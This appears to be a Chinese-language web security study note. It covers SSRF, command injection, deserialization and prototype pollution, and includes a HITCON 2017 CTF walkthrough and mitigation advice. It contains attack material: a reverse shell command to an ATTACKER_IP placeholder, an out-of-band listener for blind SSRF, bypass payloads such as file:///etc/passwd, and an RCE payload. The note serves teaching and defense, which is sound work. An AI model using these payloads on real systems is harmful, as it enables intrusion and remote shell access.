---
title: "SSRF 与服务器端漏洞：让服务器替你出手"
description: "SSRF 的四种形态与带外验证、命令注入的分隔符与反弹 Shell、反序列化与原型污染的成因，附 HITCON 2017 SSRFme 复现"
author: 薛易灿
date: 2026-04-08
tags: [ssrf, 命令注入, 反序列化, 原型污染, rce]
category: Web
type: note
draft: false
difficulty: hard
featured: false
status: published
---

## 一、SSRF：输入验证问题，不是网络问题

服务器端请求伪造的本质是：**应用拿用户给的地址去发请求，而没有限制这个地址能去哪。**

它属于输入验证类漏洞。危害的大小完全取决于这台服务器能访问什么——如果它在云上，`169.254.169.254` 就是云厂商的元数据接口，能直接拿到临时凭据。

### 四种形态

#### ① 直接回显：`url=` 参数最经典

```text
GET /fetch?url=http://127.0.0.1:8080/admin HTTP/1.1
```

参数名不止 `url`。看到下面这些都要警惕：

```text
url  uri  path  dest  redirect  target  src  image  img
load  fetch  proxy  api  host  domain  callback  webhook
```

#### ② 内网探测：平时访问不到的东西

直接浏览器访问 `10.10.12.5` 会超时，但让服务器去请求就能通——因为它在内网里。典型目标：

- `127.0.0.1:22/3306/6379/9200`：本机服务
- `169.254.169.254/latest/meta-data/`：AWS / 阿里云元数据
- 内网段 `10.0.0.0/8`、`172.16.0.0/12`、`192.168.0.0/16`
- 内网管理后台、Redis 未授权、Docker API `2375`

#### ③ 无回显 SSRF：把结果送到自己机器

没有回显时，让目标服务器主动连**你的**机器。用一个会记录请求的 HTTP 服务即可：

```python
from http.server import SimpleHTTPRequestHandler, HTTPServer

class Handler(SimpleHTTPRequestHandler):
    def end_headers(self):
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS')
        self.send_header('Access-Control-Allow-Headers', 'Content-Type')
        super().end_headers()

    def do_GET(self):
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b'Hello, GET request!')

    def do_POST(self):
        length = int(self.headers['Content-Length'])
        data = self.rfile.read(length).decode('utf-8')
        with open('data.html', 'a') as f:
            f.write(data + '\n')
        self.send_response(200)
        self.end_headers()
        self.wfile.write(f'Received: {data}'.encode())

if __name__ == '__main__':
    HTTPServer(('', 8080), Handler).serve_forever()
```

然后：

```text
http://target/profile.php?url=http://ATTACKER_IP:8080
```

请求一进来，说明服务器能出网、能连你。这套思路叫 **带外（OOB）验证**，是盲打 SSRF 的标准做法。

#### ④ 时间盲：用响应时间判断

逐条试不同资源，观察耗时。某个请求明显更慢（比如连了不通的内网 IP 等超时），说明这次请求真的发出去了。

```text
url=http://10.10.12.5:8080   → 3.2s   （内网有主机，但端口不通）
url=http://10.10.12.5:80     → 0.1s   （端口通）
```

### 绕过黑名单

服务端写 `if (url.startsWith("http://127.0.0.1")) block;` 这类判断时：

| 手法 | 示例 |
|------|------|
| 十进制 / 八进制 IP | `http://2130706433/` = `127.0.0.1` |
| 简写 | `http://127.1/`、`http://0/` |
| DNS 重绑定 | 第一次解析到公网 IP 过检查，第二次解析到 `127.0.0.1` |
| 302 跳转 | 自己搭一个返回 `Location: http://127.0.0.1` 的地址 |
| `@` 混淆 | `http://expected.com@127.0.0.1/` |
| 非 HTTP 协议 | `file:///etc/passwd`、`dict://`、`gopher://`（打 Redis 常用） |

### 实战：HITCON 2017 SSRFme

源码核心只有几行：

```php
$sandbox = "sandbox/" . md5("orange" . $_SERVER["REMOTE_ADDR"]);
@mkdir($sandbox);
@chdir($sandbox);

$data = shell_exec("GET " . escapeshellarg($_GET["url"]));
$info = pathinfo($_GET["filename"]);
$dir  = str_replace(".", "", basename($info["dirname"]));
@mkdir($dir);
@chdir($dir);
@file_put_contents(basename($info["basename"]), $data);
```

`escapeshellarg()` 把 `url` 包成单个参数，看起来安全。但它只保证「一个参数」，不保证参数内容不是选项。`GET` 是 Perl 的 LWP 工具，支持 `file:` 协议。

**第一步：列目录**。把 `./../../` 交给 `GET`，输出被写进文件，访问文件就能看到目录内容：

```text
?url=./../../&filename=123
```

**第二步：读文件**。`?url=file:flag&filename=456` 之类，把 `flag`、`readflag` 读出来。读完就知道真正的 flag 要执行 `/readflag` 才有。

**第三步：命令执行**。`escapeshellarg` 只保证整段是一个参数，挡不住参数内部的协议滥用：

```text
?url=file:|bash -c /readflag&filename=456
```

`GET` 收到的是 `file:|bash -c /readflag`，把它当 URL 处理，最终 `/readflag` 被执行，输出写进文件 `456`，访问 `456` 拿到 flag。

> 这题的教训：**控制「允许的协议」比过滤「危险字符」有效**。`escapeshellarg` 挡了分隔符，但没挡住 `file:` 这个协议本身能被用来做事。

### SSRF 缓解

- 用**允许列表**（可信域名/URL），不要用黑名单
- 禁止 `file://`、`gopher://`、`dict://`，只允许 `http/https`
- 请求前解析域名并校验 IP 是否在公网段，且**校验后不再二次解析**（防 DNS 重绑定）
- 网络分段：把发起请求的服务放进隔离网段
- 云上禁用或加固元数据服务（IMDSv2 强制 token）

## 二、命令注入：拼接就是原罪

`;`、`&`、`&&`、`||`、`|`、换行都能拼接多条命令。判断点在于应用是否把用户输入拼进 `system()`、`exec()`、`passthru()`、`shell_exec()`、`popen()` 这类函数。

### 探测用的载荷

Linux：

| 载荷 | 用途 |
|------|------|
| `whoami` | 看应用以什么身份运行 |
| `ls -la` | 找配置、环境变量、密钥 |
| `sleep 5` | 时间盲注（比 `ping` 更通用） |
| `ping -c 3 127.0.0.1` | 让应用挂起，验证盲注 |
| `nc` | 反弹 Shell |

Windows 对应换成 `whoami`、`dir`、`timeout /t 5`。

### 反弹 Shell

```bash
# 攻击机监听
sudo nc -lvnp 443
```

```bash
# 目标执行
nc ATTACKER_IP 443 -e /bin/bash
```

`nc -lvnp` 四个参数：`-l` 监听、`-v` 详细输出、`-n` 不做 DNS 解析、`-p` 指定端口。

两个经验：小于 1024 的端口需要 `sudo`；**优先用 80/443/53**，这几个端口出站通常不被防火墙拦。

## 三、反序列化：信任了不该信任的数据

序列化是把对象状态转成可存储/传输的格式，反序列化是还原。问题出在**反序列化会触发魔术方法**——攻击者控制序列化字符串，就能控制对象属性，进而控制魔术方法里调用的函数。

PHP 里：

```php
// 序列化
$note = array("title" => "My Note", "content" => "Hello");
file_put_contents('note.txt', serialize($note));

// 反序列化：如果这个字符串来自用户，就是漏洞入口
$note = unserialize(file_get_contents('note.txt'));
```

危险点在 `__destruct()`、`__wakeup()`、`__toString()` 这些会自动执行的方法。把它们串起来就是 **POP 链**：

```text
用户输入 → unserialize() → __destruct() → 调用某个类的 __toString()
        → 再调用 file_put_contents() → 写 webshell
```

三个经典案例：

- **Log4j（CVE-2021-44228）**：`${jndi:ldap://...}` 触发 JNDI 加载远程类
- **WebLogic（CVE-2015-4852）**：T3 协议反序列化，直接 RCE
- **Jenkins（CVE-2016-0792）**：CLI 反序列化

**开发侧唯一可靠的做法**：不用语言原生序列化传外部数据，改用 JSON；必须用时加签名校验，并限制可反序列化的类白名单。

## 四、原型污染：JS 的「全局变量泄漏」

JavaScript 的对象继承自 `Object.prototype`。如果某个合并函数允许 `__proto__` 作为 key，攻击者就能给**所有对象**加属性：

```javascript
// 危险的深合并
function merge(target, source) {
  for (const key in source) {
    if (typeof source[key] === 'object') {
      target[key] = merge(target[key] || {}, source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}

merge({}, JSON.parse('{"__proto__": {"isAdmin": true}}'));
console.log({}.isAdmin);   // true —— 所有对象都有了 isAdmin
```

利用方式通常是：污染 `isAdmin`、`role` 绕过权限判断；污染模板引擎选项（如 `outputFunctionName`）升级为 RCE。

修复：合并前过滤 `__proto__`、`constructor`、`prototype` 三个 key；或用 `Object.create(null)` 创建无原型对象；或用 `Object.freeze(Object.prototype)`。

## 小结

这四个漏洞有一个共同点：**它们都不是「加密没做好」，而是「信任了输入」**。SSRF 信任了 URL，命令注入信任了参数，反序列化信任了字符串，原型污染信任了 JSON 的 key。审计时只要盯住「用户输入最后交给了哪个危险函数」，就能把这一类问题一网打尽。
